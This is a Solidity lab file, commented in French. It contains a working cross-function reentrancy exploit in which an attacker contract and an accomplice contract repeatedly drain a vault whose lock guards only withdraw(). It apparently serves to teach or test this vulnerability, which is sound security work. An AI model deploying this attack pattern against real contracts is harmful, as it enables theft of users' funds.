// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;

interface ICoffreTransfert {
    function deposit() external payable;
    function transferer(address vers, uint256 montant) external;
    function withdraw() external;
}

/// @notice LABORATOIRE : le complice recoit le solde copie, le retire et le rend a l'attaquant.
contract Complice {
    ICoffreTransfert private immutable coffre;
    address payable private immutable chef;

    constructor(ICoffreTransfert c) {
        coffre = c;
        chef = payable(msg.sender);
    }

    function encaisser() external {
        require(msg.sender == chef, "pas le chef");
        coffre.withdraw();
        (bool ok,) = chef.call{value: address(this).balance}("");
        require(ok, "echec du transfert");
    }

    receive() external payable {}
}

/// @notice LABORATOIRE : attaque les deux versions du coffre, car elles ont la meme interface.
/// Pendant withdraw(), on n'appelle pas withdraw() mais transferer() : le verrou ne voit rien.
contract AttaqueTransfert {
    ICoffreTransfert public immutable coffre;
    Complice public immutable complice;
    uint256 private mise;

    constructor(address c) {
        coffre = ICoffreTransfert(c);
        complice = new Complice(coffre);
    }

    /// Chaque tour rend la mise et vole une fois son montant.
    function attaquer() external payable {
        require(msg.value > 0, "mise nulle");
        mise = msg.value;
        while (address(coffre).balance >= mise) {
            coffre.deposit{value: mise}();
            coffre.withdraw(); // nous rend la mise, et declenche receive()
            complice.encaisser(); // retire la meme mise une deuxieme fois
        }
    }

    /// Le coffre vient d'envoyer les ETH, mais notre solde n'est pas encore a 0 : on le donne au complice.
    receive() external payable {
        if (msg.sender == address(coffre)) coffre.transferer(address(complice), mise);
    }
}
